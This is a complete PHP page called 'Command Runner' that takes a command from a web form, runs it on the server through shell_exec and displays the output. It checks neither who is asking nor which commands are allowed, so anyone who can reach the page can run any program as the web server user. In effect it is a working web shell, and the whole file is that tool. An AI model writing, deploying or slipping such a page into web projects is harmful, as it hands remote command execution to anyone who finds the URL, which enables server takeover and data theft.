<?php
$output = '';
$error  = '';

// Check if shell_exec is usable at all
$disabled = array_map('trim', explode(',', ini_get('disable_functions')));
if (in_array('shell_exec', $disabled, true)) {
    $error = 'shell_exec is disabled in php.ini (disable_functions).';
} elseif (!function_exists('shell_exec')) {
    $error = 'shell_exec does not exist in this PHP build.';
} elseif (isset($_POST['cmd'])) {
    $raw = trim($_POST['cmd']);
    if ($raw !== '') {
        $parts = preg_split('/\s+/', $raw);

        // Resolve the binary path so we can report "not found" clearly
        $bin = $parts[0];
        $resolved = trim((string) shell_exec('command -v ' . escapeshellarg($bin) . ' 2>/dev/null'));

        if ($resolved === '') {
            $error = "Command not found: {$bin}";
        } else {
            $cmd = implode(' ', array_map('escapeshellarg', $parts));
            $out = shell_exec($cmd . ' 2>&1');

            if ($out === null) {
                $error = 'shell_exec returned null (command failed to start or output was discarded).';
            } elseif (trim($out) === '') {
                $output = "(command ran but produced no output)";
            } else {
                $output = $out;
            }
        }
    }
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Command Runner</title>
<style>
    :root {
        --bg: #0f172a;
        --panel: #1e293b;
        --border: #334155;
        --text: #e2e8f0;
        --accent: #38bdf8;
        --accent-hover: #0ea5e9;
        --danger: #f87171;
        --output-bg: #020617;
    }
    * { box-sizing: border-box; }
    body {
        margin: 0; min-height: 100vh;
        display: flex; align-items: center; justify-content: center;
        padding: 1.5rem;
        font-family: ui-sans-serif, system-ui, -apple-system, "Segoe UI", Roboto, sans-serif;
        background: radial-gradient(circle at top, #1e293b, var(--bg) 60%);
        color: var(--text);
    }
    .container {
        width: 100%; max-width: 640px;
        background: var(--panel);
        border: 1px solid var(--border);
        border-radius: 14px;
        padding: 1.75rem;
        box-shadow: 0 20px 50px rgba(0, 0, 0, 0.45);
    }
    h1 { margin: 0 0 1.25rem; font-size: 1.35rem; font-weight: 600; }
    form { display: flex; gap: 0.6rem; flex-wrap: wrap; }
    input[name="cmd"] {
        flex: 1 1 240px;
        padding: 0.7rem 0.9rem;
        font-size: 0.95rem;
        font-family: ui-monospace, "SF Mono", Menlo, Consolas, monospace;
        color: var(--text);
        background: var(--output-bg);
        border: 1px solid var(--border);
        border-radius: 9px;
        outline: none;
    }
    input[name="cmd"]::placeholder { color: #64748b; }
    input[name="cmd"]:focus {
        border-color: var(--accent);
        box-shadow: 0 0 0 3px rgba(56, 189, 248, 0.18);
    }
    button {
        padding: 0.7rem 1.3rem;
        font-size: 0.95rem; font-weight: 600;
        color: #04121f; background: var(--accent);
        border: none; border-radius: 9px; cursor: pointer;
    }
    button:hover { background: var(--accent-hover); }
    .output, .error {
        margin: 1.25rem 0 0;
        padding: 1rem;
        background: var(--output-bg);
        border: 1px solid var(--border);
        border-radius: 9px;
        font-family: ui-monospace, "SF Mono", Menlo, Consolas, monospace;
        font-size: 0.875rem;
        line-height: 1.5;
        white-space: pre-wrap;
        word-break: break-word;
        overflow-x: auto;
    }
    .output { color: #a5f3fc; }
    .error { color: var(--danger); border-color: rgba(248,113,113,0.3); }
</style>
</head>
<body>
<div class="container">
    <h1>Command Runner</h1>
    <form method="post">
        <input name="cmd" placeholder="ls / pwd / whoami ..." autocomplete="off" autofocus>
        <button type="submit">Run</button>
    </form>

    <?php if ($error): ?>
        <div class="error"><?= htmlspecialchars($error) ?></div>
    <?php elseif ($output !== ''): ?>
        <pre class="output"><?= htmlspecialchars($output) ?></pre>
    <?php endif; ?>
</div>
</body>
</html>